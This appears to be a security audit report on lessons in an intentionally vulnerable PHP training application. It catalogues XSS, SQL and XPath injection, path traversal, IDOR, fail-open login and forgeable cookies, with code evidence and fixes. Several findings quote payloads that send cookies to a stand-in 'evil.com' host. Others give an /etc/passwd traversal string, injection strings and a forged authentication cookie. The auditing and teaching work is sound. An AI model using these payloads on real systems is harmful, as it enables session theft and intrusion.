
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped POST parameters in lesson output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: Both `$_POST['user']` and `$_POST['resource']` are interpolated directly into an HTML string that is appended to `$this->htmlContent` and rendered to the browser without any HTML-encoding (no `htmlspecialchars`/template escaping). An attacker who can induce a victim to submit a crafted request (or submit it themselves and share the resulting page state) can inject arbitrary markup/JavaScript, e.g. `user=<script>document.location='//evil/?c='+document.cookie</script>` or `resource=<img src=x onerror=alert(1)>`. The script executes in the context of the application origin, enabling session/cookie theft, defacement, or actions performed as the victim user. Notably, `$_POST['user']` is echoed even when it does not correspond to a known user (the lookup at line 68 returns `-1`), so the injection is not constrained by valid user names.

### [MEDIUM] Broken access control — permission check trusts client-supplied identity
- **File**: `challenges/single/AccessControlMatrix/index.php:67-81`
- **CWE**: CWE-285
- **Evidence**:
```php
if (isset($_POST['user'])) {
    $userId = $this->getUserId($_POST['user']);
    $resource = $_POST['resource'];
    ...
    if (\jf::Check($resource, $userId)) {
        $string .= "<span class='text-success'>Access Granted</span></h4>";
        if ($resource == "account_manager" && $userId != ($this->getUserId("Mark"))) {
            $this->setCompleted(true);
        }
```
- **Explanation**: The access-control decision is made for an identity taken directly from the request (`$_POST['user']`) rather than the authenticated session user. Any caller can specify an arbitrary user name (e.g. `Mark`, the admin-role user) and have the server evaluate `\jf::Check()` for that identity, gaining information about which resources any user can access (authorization oracle), and can complete the lesson by selecting any non-Mark user for the `account_manager` resource — the "user" role (id 101/Shivam) is incorrectly granted the `account_manager` permission at line 139, so a low-privilege role passes a restricted-resource check. This demonstrates a horizontal/vertical authorization bypass: privilege decisions are driven by client-controlled data and misassigned permissions rather than the server-side session identity.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on destructive "Delete" action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862 (Missing Authorization) / CWE-285
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered for admins (line 191-197), but the server-side handler performs **no role check** before executing the deletion. The only restriction is that a user cannot delete their own ID. Any authenticated user — including a low-privilege `employee` — can tamper with the POST body (`action=Delete&user=<any_id>`) and delete arbitrary accounts, including the `admin` account, causing full data loss and denial of the admin's session. The authorization decision (which actions are permitted) is enforced only in the presentation layer, which is exactly the business-layer access control flaw this code fails to prevent.

### [HIGH] Insecure Direct Object Reference on "View" action exposing PII and card data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `:202-243`)
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-200
- **Evidence**:
```php
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
}
...
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <th>Salary</th><td>$userDetails[salary]</td>
    <th>Credit Card</th><td>$userDetails[cc_no]</td>
```
- **Explanation**: The "View" handler takes the target user ID directly from `$_POST['user']` without verifying that the logged-in user is authorized to view that record. Any authenticated user (including `employee`, whose UI only offers their own ID) can submit `action=View&user=7` and retrieve any other user's full profile: name, address, phone, **salary**, and full **credit card number** and limit. This is a horizontal privilege escalation / IDOR leading to exposure of sensitive financial data.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263-267` (and `:301`, `:305-322`)
- **CWE**: CWE-256 (Unprotected Storage of Credentials)
- **Evidence**:
```php
private function validateLogin($user, $pass)
{
    $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
    return (count($userResult) > 0 ? 1: 0);
}
...
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
```
- **Explanation**: Passwords are stored as plaintext in the database and validated by direct string comparison (`password = ?`). Anyone with read access to the database (e.g., via any SQL injection elsewhere in the application, a backup leak, or the IDOR above if extended) obtains all users' cleartext credentials, enabling account takeover and credential reuse attacks. No password hashing (bcrypt/argon2) is used.

### [MEDIUM] Credit card numbers stored unencrypted
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:302` (and `:236`, `:308-321`)
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```php
phone varchar(20), salary int, cc_no varchar(20),
cc_limit varchar(10))
...
('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
'New York, NY', '443-689-0192', '55000', '2578546969853547', '5000'),
```
- **Explanation**: Full primary account numbers (PANs, e.g. `2578546969853547`) are stored in cleartext in the database and rendered in HTML (`$userDetails[cc_no]`). Combined with the IDOR on the View action, any authenticated low-privilege user can harvest other users' credit card numbers. Cardholder data must not be stored unencrypted (PCI DSS Req. 3.4); only truncated/tokenized values should be retained.

### [LOW] Hardcoded plaintext seed credentials including admin password
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:305-322`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
('admin', 'John', 'Wayne', 'john', '129 Third St',
'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: The admin account's password (`john`) is embedded in source code, so anyone with repository access knows the privileged credentials. In a real deployment this would grant an attacker immediate admin access; even in this training context it hardcodes a privileged credential in plaintext source.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication: exceptions during credential check authenticate the attacker
- **File**: `challenges/single/FailOpenAuthentication/index.php:76-91`
- **CWE**: CWE-288
- **Evidence**:
```
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session is written *before* the credential check, and the failed-login path that deletes the session is skipped entirely when the check throws. Supplying a username without a `password` field (or any malformed input that raises an error/exception inside the comparison) makes the `catch` branch execute: the session previously saved at line 76 is never deleted and the request proceeds as an authenticated user (line 99 reads the session and shows the welcome message). An attacker can therefore log in as `webgoat` with **no password at all** by simply omitting the `password` parameter — a classic fail-open design where error handling grants access instead of denying it.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (line 76) and is stored in the session, then interpolated into HTML without any HTML-encoding. An attacker who submits `<script>document.location='//evil.com/?c='+document.cookie</script>` as the username gets it persisted in their session and rendered on every authenticated page view. If the attacker can get another user to submit such a value (or the username is reflected in shared contexts), the script executes in the victim's browser, enabling session theft/defacement. Use `htmlspecialchars($username, ENT_QUOTES, 'UTF-8')`.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Credentials are embedded in source code. Anyone with read access to the codebase (or a leaked copy) obtains valid login credentials, and the same trivial password is shared by all deployments. Credentials should be stored outside the code (environment/secret store) and salted-hashed if verification is needed.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Missing access control on administrative configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-288
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The configuration page is protected only by a guessable URL pattern (`/conf`), with no authentication or authorization check whatsoever. Any unauthenticated user who navigates to (or forces) a request whose route ends in `/conf` reaches `showConfig()`, which exposes the administrative "reset the admin password" functionality (line 84). An attacker merely guesses or brute-forces the URL to gain access to admin configuration, resulting in full account takeover of the admin account. Additionally, because the check reads from `$_REQUEST` (which typically merges GET, POST, and COOKIE data depending on `request_order`), the access control can even be satisfied by supplying `__r=.../conf` in a cookie or POST body rather than the URL, further trivializing the bypass.

Note: this appears to be an intentionally vulnerable lesson in a security-training application, where this flaw is the teaching objective; in any real deployment this pattern constitutes a genuine broken-access-control vulnerability.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The user-supplied `$_POST['username']` value is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`/`htmlentities`) or input validation. An attacker can submit `username` containing a payload such as `<script>document.location='//evil.com/?c='+document.cookie</script>` (or `<img src=x onerror=...>`); when the condition is satisfied (or in any code path where the value is echoed back), the payload executes in the victim's browser session. Since the value is attacker-controlled input reflected into the page, this is a classic reflected XSS that can be used for session hijacking, credential theft, or defacement of the lesson page.

### [LOW] Hardcoded secret in source code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The password is embedded as a plaintext constant in the source code and is additionally echoed back into the HTML response on success (line 81). Anyone with read access to the repository/source can retrieve the credential without solving the challenge, and the value may be reused elsewhere if treated as a real secret. Secrets should be stored outside the codebase (e.g., environment configuration) and never be displayed back to the user.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, which mimics a session identifier (`SESSION-123456678`), is emitted with the `httponly` parameter set to `false`. Any injected JavaScript (e.g., via a stored/reflected XSS elsewhere in the application, which this lesson category itself implies is possible) can read it with `document.cookie` and exfiltrate the session token. Note: this appears intentional as the core mechanic of the "HTTPOnly Test" training lesson (line 76 shows the "fixed" variant with `true`), but in a real deployment shipping a session cookie without HttpOnly is a concrete weakness.

### [LOW] Lesson completion state controllable via unauthenticated POST parameter
- **File**: `challenges/single/HTTPOnly/index.php:81-83`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
if (isset($_POST['success'])) {
     $this->setCompleted(true);
}
```
- **Explanation**: The lesson is marked as completed purely based on a client-supplied `success` POST parameter with no server-side validation that the lesson objective was actually achieved. Any user (or an automated script) can POST `success=1` to mark the lesson complete without performing the exercise. In a training/grading platform this undermines the integrity of progress tracking and any scoring built on top of `setCompleted()`.

## challenges/single/HiddenFields/index.php

### [HIGH] Client-side price control — hidden form field trusted for charge amount
- **File**: `challenges/single/HiddenFields/index.php:65-68`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The server derives the charged amount entirely from `$_POST['price']`, a value supplied by the client (transmitted as a hidden HTML field, per the lesson content). An attacker simply intercepts the request (or edits the hidden field in the DOM) and sets `price` to any value (e.g. `0.01` or `1`), causing the server to charge an attacker-controlled amount instead of the real product price — a classic parameter-tampering / e-commerce price-manipulation flaw that would allow purchasing items for arbitrary prices and defrauding the merchant. The correctness check (`price < 3000`) is performed only against the attacker-controlled input, so no server-side validation or session-side authoritative price lookup exists to prevent this. This weakness is intentional here (the page is an "Exploiting Hidden Fields" training lesson), but the code pattern itself is genuinely exploitable and is the vulnerability the lesson is meant to demonstrate; in a production system the fix is to look up the price from server-side data keyed by a non-sensitive product identifier.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input in lesson output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and then appended directly to `$this->htmlContent` without any HTML encoding (`htmlspecialchars`/`htmlentities`). Any attacker-supplied markup is rendered in the victim's browser. Since the code itself replaces `\n` with `<br>` and deliberately renders raw input, a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>` (submitted as `%3Cscript%3E...`) will execute in the context of the application's origin when a victim (or the attacking user) views the lesson page. This enables session hijacking, credential theft, and defacement of the training page. The `<br>` replacement only converts newlines; it does not sanitize any other HTML metacharacters, so the reflected XSS is fully exploitable.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via concatenation of user-controlled POST input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` parameter from `$_POST` (line 106: `$this->getWeatherInfo($_POST['station'])`) is concatenated directly into the SQL query without parameterization, type casting, or escaping. An attacker can submit `101 OR 1 = 1` to return all rows (which is the lesson's success condition at line 121), or craft payloads such as `101 UNION SELECT ...` or `101; DROP TABLE ...` (depending on the underlying driver's multi-statement support) to exfiltrate or destroy data. Even though the displayed query at line 89 hints at the flaw, no sanitization is applied anywhere before `getWeatherInfo()` is called with raw POST data.

### [HIGH] Reflected XSS in echoed query preview
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw value of `$_POST['station']` is interpolated into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a request with `station=<script>document.location='https://evil.com/?c='+document.cookie</script>` (posted via a forged auto-submitting form or an induced request) so that arbitrary JavaScript executes in the victim's browser in the context of the application, enabling session theft, defacement, or CSRF-style actions.

### [MEDIUM] Reflected XSS via unsanitized database output
- **File**: `challenges/single/NumericSQLInjection/index.php:109-116`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "
<tr>
    <td>$result[station]</td>
    <td>$result[name]</td>
    <td>$result[state]</td>
    <td>$result[min_temp]</td>
    <td>$result[max_temp]</td>
</tr>";
```
- **Explanation**: Query results are interpolated into HTML without output encoding. Combined with the SQL injection above (or a `UNION SELECT` payload), an attacker controls the values in these columns and can inject arbitrary HTML/JavaScript into the rendered table — e.g., `station=101 UNION SELECT '<img src=x onerror=alert(1)>',... -- `. This is a second-order/reflected XSS chain reachable through the same unparameterized query at line 147.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory path without any normalization or containment check (e.g. `realpath()` + `strpos($realpath, $allowedDir) === 0`). An attacker can POST `file=../../../../etc/passwd` (or `../../config.php`, etc.) and `file_get_contents()` will read and display the contents of any file readable by the web server user, outside the intended `files/` directory. The `strpos($fileName, "/")` check on line 95 is only the "success" condition for the lesson, not a security control — it does not block the traversal. This exposes application source code, credentials, and system files.

### [MEDIUM] Reflected XSS via unsanitized `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw user-controlled `$_POST['file']` value is interpolated into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can submit `file=<img src=x onerror=alert(document.cookie)>` (optionally combined with a null byte or traversal payload that still fails `file_exists()`, or one that succeeds) and the payload is rendered in the victim's browser. Since the request is a POST to the same page, an attacker can lure a victim to an auto-submitting form and execute arbitrary JavaScript in the context of the application (session/cookie theft, actions on behalf of the user).

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected XSS via unescaped user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: The raw value of `$_POST['content']` (line 79) is stored in the session and later concatenated directly into `$this->htmlContent` (line 148) without any HTML encoding. Any content containing `?SID=` passes the stage-1 validation, so an attacker can submit e.g. `?SID=<script>document.location='//evil.com/?c='+document.cookie</script>` as the "email body". The script is then rendered into the page on every subsequent stage-2 view for that session (a self-stored XSS that can also be triggered by luring the victim through the same POST). It executes in the application origin, enabling session-cookie theft, CSRF against the training platform, and session hijacking.

### [MEDIUM] Host header injection into HTML output leading to XSS
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79 (also CWE-644: Improper Neutralization of HTTP Header for Scripting Syntax)
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is fully attacker-controlled (the `Host` request header) and is interpolated unescaped into an HTML attribute, which is then injected into the page (line 128). Since PHP accepts a `Host:` header containing arbitrary characters, a request such as `Host: '><script>alert(document.cookie)</script>` causes the generated anchor to break out of the attribute and inject script into the DOM. Combined with the fact that `REQUEST_URI` (also attacker-controlled, e.g. via query-string payload) is likewise unsanitized, this yields reflected XSS on every stage that calls `replaceURLInContent()` (stage 1 rendering, line 137).

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid login credentials (`jane`/`tarzan`) are hardcoded in the source (line 89 compares `$_POST` against these constants). Anyone with access to the deployment, source repository, or public distributions of this code can use these credentials to bypass the lesson's login stage. Even though this is a training application, shipping credentials in source is a concrete weakness; if the same constants or pattern are reused in real deployments, it directly grants unauthorized access.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie using trivially reversible obfuscation
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72` (and 91–99, 131–138)
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication token is not cryptographically signed or hashed; it is merely a Caesar cipher (+1 on every character) followed by a string reversal, applied to `username + "12345"`. Both the scheme and the salt are fully visible in the source, so an attacker can compute a valid cookie for any account offline. For example, `alice` + `12345` = `alice12345`, which encodes to `54321ecila` — sending `Cookie: AuthCookie=54321ecila` grants an authenticated session as `alice` without ever knowing her password (this account isn't even reachable via the login form, since only `webgoat` and `owasp` have login credentials). Impact: complete authentication bypass for all three accounts.

### [HIGH] Hardcoded plaintext credentials
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35, 71-76`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const SALT = "12345";
...
if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Login credentials are hard-coded in source (`webgoat`/`webgoat`, `owasp`/`owasp`), and the password is simply the username repeated, making accounts trivially guessable by anyone with access to the codebase — or even without it, since the credentials follow an obvious pattern. Passwords are also stored and compared in plaintext with no hashing. Anyone reading (or decompiling) the source gains full access to these accounts.

### [LOW] Session cookie set without HttpOnly/Secure flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72, 75`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The authentication cookie is emitted without `HttpOnly`, `Secure`, or `SameSite` attributes, making it readable by JavaScript (e.g., via `document.cookie` after an XSS) and transmittable over plaintext HTTP, increasing the risk of session theft.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into an XPath 1.0 expression without any sanitization, escaping, or parameterization. An attacker can submit e.g. `username = "' or '1'='1` (or `username = "admin' or 'a'='a`) to break out of the `loginID` literal, making the predicate always true and returning every `<employee>` node. Impact:
  1. **Authentication bypass**: the "login" succeeds without knowing valid credentials (any query returning >1 match marks the challenge completed).
  2. **Data exfiltration**: the full XML dataset (login IDs, account numbers, salaries — potentially other sensitive employee fields) is rendered back to the attacker in the response table, enabling complete enumeration of the XML document via crafted boolean predicates (blind XPath extraction) such as `' or substring(name(/*),1,1)='e` when only partial data is echoed.

Note: this code is an intentionally vulnerable lesson (WebGoat challenge), but the flaw is real and exploitable exactly as described by anyone with access to the running application.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped `pin` parameter
- **File**: `challenges/single/XSS1/index.php:70-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML string that is appended to the page output with no encoding (`htmlspecialchars`, etc.). An attacker can submit a `pin` such as `<script>document.location='http://evil/?c='+document.cookie</script>` or an `<img src=x onerror=...>` payload; since the value is reflected into the DOM on error, any victim who visits/triggers the crafted request (e.g., via a malicious link with auto-submitted POST or an attacker-hosted form) executes attacker-controlled JavaScript in the application's origin. This allows cookie/session theft, credential harvesting (the lesson page itself contains a credit card form field), and actions performed under the victim's session.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
```
```php
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
```
- **Explanation**: User-supplied input from `$_POST['message']` (line 65) is stored in the database via `addMessage()` without any sanitization or validation, and is later rendered directly into the HTML output at line 78 (`"<li>$message[message]</li>"`) without `htmlspecialchars()` or any output encoding. Because the payload is persisted in the `lesson_XSS2_messages` table, an attacker can inject a script payload (e.g. `<script>document.location='http://evil.com/?c='+document.cookie</script>`) once, and it will execute in the browser of **every** user who subsequently views the page — enabling session hijacking, credential theft, or defacement. This is a classic stored/persistent XSS (Type 2), which is more severe than reflected XSS since the payload does not require a crafted link and fires automatically on page load.

Note: The SQL statements in `addMessage()` (line 111) properly use a parameterized placeholder (`?`), so no SQL injection is present despite the string-concatenation of the table name (which is a hardcoded class constant, not user input).

## challenges/single/XSS3/index.php

### [HIGH] Reflected/DOM Cross-Site Scripting via unsanitized POST message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-controlled `$_POST['message']` value is passed directly to `addMessage()` with no output encoding, sanitization, or validation. The lesson ("XSS 3 (DOM)", hints referencing `&lt;script&gt;` and the URL fragment) confirms this value is ultimately rendered into the page/DOM without escaping. An attacker can submit a payload such as `<script>document.location='//evil.com/?c='+document.cookie</script>` (or inject it via the URL fragment handled by the lesson's JavaScript), causing arbitrary JavaScript execution in the context of any user viewing the message. Impact includes session/cookie theft, session hijacking, defacement, and scripted actions performed as the victim.

Note: this weakness is the intentionally built-in vulnerability of the WebGoat training lesson itself; in any real application it would constitute a serious XSS flaw.
